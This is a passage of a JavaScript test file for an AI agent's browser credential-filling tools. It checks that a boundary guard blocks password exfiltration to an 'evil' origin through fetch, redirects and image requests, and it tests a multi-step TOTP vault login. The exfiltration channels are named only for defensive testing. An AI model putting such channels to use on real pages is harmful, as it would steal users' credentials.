        assert.match(String(err?.message || err), /browser boundary|approved https origin/i);
      }
      await new Promise((r) => setTimeout(r, 300));
      assert.equal(evilRequests.length, 0, "CDP Fetch boundary guard must block JS onchange cross-origin fetch");
    }

    // 3c. Same-origin POST returns 307 redirect to evilServer
    {
      const url = `${trustedServer.origin}/page-307-redirect`;
      await browser.open(chatId, url);
      const doc = await browser.bind(chatId, url);
      await assert.rejects(
        () => browser.fill(
          {
            chatId,
            url,
            document: doc,
            fields: [{ key: "password" }],
            submit: { selector: "#submit-btn" },
          },
          { password: dummySecret },
          AbortSignal.timeout(10_000),
        ),
        /browser boundary|approved https origin/i,
        "CDP Fetch boundary guard must catch and block 307 cross-origin redirect",
      );
      await new Promise((r) => setTimeout(r, 300));
      assert.equal(evilRequests.length, 0, "CDP Fetch boundary guard must block 307 cross-origin redirect");
    }

    // 4. LinkedIn-style nameless, formless login inputs (generated _R_* ids + autocomplete)
    {
      const url = `${trustedServer.origin}/page-linkedin-nameless`;
      const opened = await browser.open(chatId, url);
      assert.equal(opened.fields.length, 2, "inspect must discover nameless, formless login inputs");
      assert.equal(opened.fields[0].key, "username");
      assert.equal(opened.fields[0].autocomplete, "username");
      assert.equal(opened.fields[1].key, "current-password");
      assert.equal(opened.fields[1].autocomplete, "current-password");
      assert.equal(opened.buttons.length, 1);
      assert.equal(opened.buttons[0].text, "Sign in");

      // Fill by autocomplete keys and submit via the formless Sign in button
      const submitsBefore = okSubmits.length;
      const doc1 = await browser.bind(chatId, url);
      await browser.fill(
        {
          chatId,
          url,
          document: doc1,
          fields: [
            { key: "username", kind: "text" },
            { key: "current-password", kind: "password" },
          ],
          submit: true,
        },
        { username: "colt@example.com", "current-password": dummySecret },
        AbortSignal.timeout(10_000),
      );
      await new Promise((r) => setTimeout(r, 300));
      assert.equal(okSubmits.length, submitsBefore + 1, "formless Sign in button must submit to approved origin");
      assert.ok(okSubmits[okSubmits.length - 1].body.includes("colt@example.com"));
      assert.ok(okSubmits[okSubmits.length - 1].body.includes('"hasPassword":true'));

      // Fill by LinkedIn-style alias keys (session_key / session_password) and generated underscore IDs
      const doc2 = await browser.bind(chatId, url);
      await browser.fill(
        {
          chatId,
          url,
          document: doc2,
          fields: [
            { key: "session_key", kind: "text" },
            { key: "session_password", kind: "password" },
          ],
          submit: true,
        },
        { session_key: "alias@example.com", session_password: dummySecret },
        AbortSignal.timeout(10_000),
      );
      await new Promise((r) => setTimeout(r, 300));
      assert.equal(okSubmits.length, submitsBefore + 2);
      assert.ok(okSubmits[okSubmits.length - 1].body.includes("alias@example.com"));

      const doc3 = await browser.bind(chatId, url);
      await browser.fill(
        {
          chatId,
          url,
          document: doc3,
          fields: [
            { key: "_R_e3ppriejj35656j6_", kind: "text" },
            { key: "_R_p4ssw0rd998877_", kind: "password" },
          ],
          submit: true,
        },
        { _R_e3ppriejj35656j6_: "id-match@example.com", _R_p4ssw0rd998877_: dummySecret },
        AbortSignal.timeout(10_000),
      );
      await new Promise((r) => setTimeout(r, 300));
      assert.equal(okSubmits.length, submitsBefore + 3);
      assert.ok(okSubmits[okSubmits.length - 1].body.includes("id-match@example.com"));
    }

    // 5. DENY AT BROWSER NETWORK BOUNDARY: secret-carrying Image GET exfiltration is still blocked
    {
      const url = `${trustedServer.origin}/page-img-leak`;
      await browser.open(chatId, url);
      const doc = await browser.bind(chatId, url);
      await assert.rejects(
        () => browser.fill(
          {
            chatId,
            url,
            document: doc,
            fields: [{ key: "password" }],
          },
          { password: dummySecret },
          AbortSignal.timeout(10_000),
        ),
        /browser boundary|approved https origin/i,
        "CDP Fetch boundary guard must block secret-carrying Image GET exfiltration",
      );
      await new Promise((r) => setTimeout(r, 250));
      assert.equal(evilRequests.length, 0, "Secret-carrying Image GET must never reach evil origin");
    }

    // 6. BIND TRAILING-SLASH NORMALIZATION + CLEAR MISMATCH ERROR + POST-LOGIN 2FA/DETACH FLOW
    {
      const loginWithSlash = `${trustedServer.origin}/login/`;
      const loginWithoutSlash = `${trustedServer.origin}/login`;
      await browser.open(chatId, loginWithSlash);

      // Binding without trailing slash succeeds when page redirected to /login/
      const bound = await browser.bind(chatId, loginWithoutSlash);
      assert.equal(bound.url, loginWithSlash);
      assert.ok(bound.token);

      // Binding against a different path reports a URL mismatch instead of claiming the browser is closed
      await assert.rejects(
        () => browser.bind(chatId, `${trustedServer.origin}/different-page`),
        /screen browser is open on .*\/login\/, not .*\/different-page/i,
      );

      // Binding against a different origin is rejected with URL mismatch
      await assert.rejects(
        () => browser.bind(chatId, `${evilServer.origin}/login`),
        /screen browser is open on/i,
      );

      // Fill without submit (mirrors LinkedIn page_fill -> click Sign in -> 2FA flow)
      await browser.fill(
        {
          chatId,
          url: bound.url,
          document: bound,
          fields: [{ key: "email" }, { key: "password" }],
        },
        { email: dummyEmail, password: dummySecret },
        AbortSignal.timeout(10_000),
      );
      assert.equal(Boolean(browser.session?.boundaryGuard?.active), true, "guard stays armed until sign-in navigation");

      // Benign cross-origin static asset (no secret) loads while still on the login page
      const cdnCountBefore = evilRequests.length;
      const staticLoaded = await browser.session.send("Runtime.evaluate", {
        awaitPromise: true,
        returnByValue: true,
        expression: `new Promise((resolve) => {
          const link = document.createElement("link");
          link.rel = "stylesheet";
          link.href = ${JSON.stringify(`${evilServer.origin}/static/login.css`)};
          link.onload = () => resolve(true);
          link.onerror = () => resolve(false);
          document.head.appendChild(link);
          setTimeout(() => resolve(false), 3000);
        })`,
      });
      assert.equal(staticLoaded?.result?.value, true, "benign cross-origin HTTPS stylesheet must load while guarded");
      assert.equal(evilRequests.length, cdnCountBefore + 1);

      // Now click Sign in -> POST /submit-2fa -> 303 /checkpoint/2fa
      await browser.session.send("Runtime.evaluate", {
        expression: `document.getElementById("submit-btn").click()`,
      });
      const deadline = Date.now() + 5000;
      let pollStatus = "";
      while (Date.now() < deadline) {
        const res = await browser.session.send("Runtime.evaluate", {
          returnByValue: true,
          expression: `document.getElementById("poll-status")?.textContent || ""`,
        });
        pollStatus = res?.result?.value || "";
        if (pollStatus === "polled" || pollStatus.startsWith("error:")) break;
        await new Promise((r) => setTimeout(r, 80));
      }
      assert.equal(pollStatus, "polled", "post-login 2FA cross-origin fetch poll must succeed without ERR_BLOCKED_BY_CLIENT");
      assert.equal(browser.session?.boundaryGuard, null, "boundary guard must auto-detach after main-frame sign-in navigation");

      // Post-login navigation to another origin / refresh must not hit ERR_BLOCKED_BY_CLIENT
      await browser.session.send("Page.navigate", { url: `${evilServer.origin}/post-login-landing` });
      await new Promise((r) => setTimeout(r, 400));
      const { frameTree } = await browser.session.send("Page.getFrameTree");
      assert.equal(frameTree.frame.unreachableUrl || "", "", "post-login navigation must not fail with ERR_BLOCKED_BY_CLIENT");
      assert.equal(frameTree.frame.url, `${evilServer.origin}/post-login-landing`);
    }
  },
);

const nativeChromeBin = findChromiumExecutable();

test(
  "HTTPS Built-in Chromium (NativeBrowserEngine + BrowserRouter + SecureInputs) end-to-end vault login: multi-step, TOTP, trailing slash, secret lock, grant separation",
  { skip: !nativeChromeBin ? "No Chromium/Chrome binary available on this host" : false },
  async (t) => {
    const workDir = mkdtempSync(join(tmpdir(), "botkins-native-vault-e2e-"));
    t.after(() => rmSync(workDir, { recursive: true, force: true }));

    const tls = generateSelfSignedCert(workDir);
    const submissions = [];
    const server = https.createServer({ key: tls.key, cert: tls.cert }, (req, res) => {
      if (req.url === "/login") {
        // Trailing-slash redirect!
        res.writeHead(302, { Location: "/login/" });
        res.end();
        return;
      }
      if (req.url === "/login/") {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><title>Step 1 & 2 Login</title>
          <body>
            <div id="step1">
              <input id="email" name="email" type="email" autocomplete="username" placeholder="Email">
              <button id="next-btn" type="button">Next</button>
            </div>
            <div id="step2" style="display:none">
              <input id="pw" name="password" type="password" autocomplete="current-password" placeholder="Password">
              <button id="sign-in" type="button">Sign in</button>
            </div>
            <script>
              document.getElementById('next-btn').addEventListener('click', () => {
                if (document.getElementById('email').value) {
                  document.getElementById('step1').style.display = 'none';
                  document.getElementById('step2').style.display = 'block';
                }
              });
              document.getElementById('sign-in').addEventListener('click', () => {
                fetch('/api/auth', {
                  method: 'POST',
                  headers: { 'content-type': 'application/json' },
                  body: JSON.stringify({
                    email: document.getElementById('email').value,
                    pwLen: document.getElementById('pw').value.length,
                  }),
                }).then(() => { location.href = '/2fa'; });
              });
            </script>
          </body>`);
        return;
      }
      if (req.url === "/api/auth" && req.method === "POST") {
        let body = "";
        req.on("data", (c) => (body += c));
        req.on("end", () => {
          submissions.push(JSON.parse(body || "{}"));
          res.writeHead(200, { "content-type": "application/json" });
          res.end('{"ok":true}');
        });
        return;
      }
      if (req.url === "/2fa") {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><title>2FA</title>
          <body>
            <input id="totp" name="otp" type="text" autocomplete="one-time-code" placeholder="Code">
            <button id="verify" type="button">Verify</button>
            <div id="done">pending</div>
            <script>
              document.getElementById('verify').addEventListener('click', () => {
                fetch('/api/2fa', {
                  method: 'POST',
                  headers: { 'content-type': 'application/json' },
                  body: JSON.stringify({ code: document.getElementById('totp').value }),
                }).then(() => { document.getElementById('done').textContent = 'verified'; });
              });
            </script>
          </body>`);
        return;
      }
      if (req.url === "/api/2fa" && req.method === "POST") {
        let body = "";
        req.on("data", (c) => (body += c));
        req.on("end", () => {
          submissions.push(JSON.parse(body || "{}"));
          res.writeHead(200, { "content-type": "application/json" });
          res.end('{"ok":true}');
        });
        return;
      }
      res.writeHead(404);
      res.end();
    });
    await new Promise((r) => server.listen(0, "127.0.0.1", r));
    const origin = `https://127.0.0.1:${server.address().port}`;
    t.after(() => {
      server.closeAllConnections?.();
      server.close();
    });

    const engine = new NativeBrowserEngine({
      executable: nativeChromeBin,
      allowPrivate: true,
      persist: false,
      displayMode: "headless",
      dataDir: workDir,
      extraArgs: ["--ignore-certificate-errors"],
      idleMs: 60_000,
    });
    t.after(() => engine.close());

    const router = new BrowserRouter({
      extension: { devices: () => [], tools: () => [] },
      nativeEngine: engine,
      nativeEnabled: () => true,
    });

    const creds = new Credentials({
      dir: join(workDir, "vault"),
      protect: (s) => Buffer.from(String(s), "utf8").toString("base64"),
      reveal: (s) => Buffer.from(String(s), "base64").toString("utf8"),
    });
    const grants = new CredentialGrants({ file: join(workDir, "grants.json") });
    const secretPw = "NativeVaultE2E!4422";
    const totpBase32 = "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ";
    const credId = await creds.save({
      name: "Native E2E Login",
      kind: "login",
      username: "colt@example.test",
      website: origin,
      value: secretPw,
      totpSecret: totpBase32,
    });

    const cards = [];
    let nextCardAction = "remember";
    const chat = { id: "chat-native-e2e" };
    const bot = { id: "glory", name: "Glory" };
    const run = { id: "run-native-e2e" };
    const task = { id: "task-native-e2e", stopped: false, ended: false };
    const fakeWs = {
      closing: false,
      active: new Map([[chat.id, task]]),
      accessForTurn: () => ({ member: false }),
      peopleOf: () => ({ invited: [] }),
      interactions: {
        request: async (_chat, _task, card) => {
          cards.push(card);
          assert.ok(!JSON.stringify(card).includes(secretPw));
          return { action: nextCardAction };
        },
      },
    };
    const secureInputs = new SecureInputs(fakeWs, performSecureUse, {
      credentials: () => creds,
      credentialGrants: grants,
      browserTools: router,
      savedLogins: (_chatId, o, opts) => creds.findForSite({ url: opts?.url ?? o, query: opts?.query }),
    });
    const useCredential = secureInputs.tools(bot, chat, run, task).find((x) => x.name === "use_credential").handler;

    // 1. Open /login (which 302-redirects to /login/ with trailing slash)
    const opened = await router.call("browser_open", { browser: "native", url: `${origin}/login`, snapshot: true });
    const tabId = opened.id ?? opened.tabId;
    assert.ok(opened.url.endsWith("/login/"), "Should follow trailing-slash redirect");

    // 2. Step 1: fill email by ref (passing destination WITHOUT trailing slash!) and Remember for page_fill
    const emailEl = (opened.snapshot?.elements ?? opened.elements).find((e) => e.inputName === "email");
    nextCardAction = "remember";
    const step1 = JSON.parse(await useCredential({
      credentialId: credId,
      operation: "page_fill",
      destination: `${origin}/login`,
      fields: [{ ref: emailEl.ref, source: "username" }],
    }));
    assert.equal(cards.length, 1);
    assert.equal(step1.applied, true);

    await router.call("browser_click", { browser: "native", tabId, selector: "#next-btn" });
    const step2Snap = await router.call("browser_snapshot", { browser: "native", tabId });
    const pwEl = step2Snap.elements.find((e) => e.inputName === "password");
    assert.ok(pwEl, "Step 2 password field must appear after clicking Next");

    // 3. Step 2: fill password WITHOUT submit -> reuses page_fill standing grant (0 new cards), locks tab!
    const step2Fill = JSON.parse(await useCredential({
      credentialId: credId,
      operation: "page_fill",
      destination: `${origin}/login`,
      fields: [{ ref: pwEl.ref, source: "value" }],
    }));
    assert.equal(cards.length, 1, "Fill-only reuses standing page_fill grant");
    assert.equal(step2Fill.applied, true);
    assert.ok(!JSON.stringify(step2Fill).includes(secretPw));
    // Verify secret lock active on native tab before submit
    await assert.rejects(
      router.call("browser_eval", { browser: "native", tabId, expression: "document.getElementById('pw').value" }),
      /securely filled value/i,
    );

    // 4. Submit with page_fill + submit: true -> MUST raise new card (standing grant separation!), submits and navigates to /2fa (auto-unlocking lock)
    nextCardAction = "approve";
    const step2Submit = JSON.parse(await useCredential({
      credentialId: credId,
      operation: "page_fill",
      destination: `${origin}/login`,
      fields: [{ ref: pwEl.ref, source: "value" }],
      submit: { selector: "#sign-in" },
    }));
    assert.equal(cards.length, 2, "fill-only standing grant must NOT authorize fill+submit");
    assert.equal(step2Submit.applied, true);
    assert.equal(step2Submit.submitted, true);

    // Wait for /2fa navigation and verify auto-unlock
    await new Promise((r) => setTimeout(r, 300));
    assert.equal(engine.getSecretLock(tabId), null, "Post-submit navigation to /2fa must auto-unlock secret lock");
    assert.equal(submissions.length, 1);
    assert.equal(submissions[0].email, "colt@example.test");
    assert.equal(submissions[0].pwLen, secretPw.length);

    // 5. Step 3: fill TOTP into /2fa and submit; TOTP code is scrubbed from output
    const twoFaSnap = await router.call("browser_snapshot", { browser: "native", tabId });
    const otpEl = twoFaSnap.elements.find((e) => e.inputName === "otp");
    assert.ok(otpEl, "2FA input must be visible on /2fa");
    nextCardAction = "approve";
    const totpRes = JSON.parse(await useCredential({
      credentialId: credId,
      operation: "page_fill",
      destination: `${origin}/2fa`,
      fields: [{ ref: otpEl.ref, source: "totp" }],
      totp: true,
      submit: { selector: "#verify" },
    }));
    assert.equal(totpRes.applied, true);
    assert.equal(totpRes.submitted, true);
    await new Promise((r) => setTimeout(r, 250));
    assert.equal(submissions.length, 2);
    assert.match(submissions[1].code, /^\d{6}$/);
    assert.ok(!JSON.stringify(totpRes).includes(submissions[1].code), "TOTP code must never leak in tool output");
  },
);


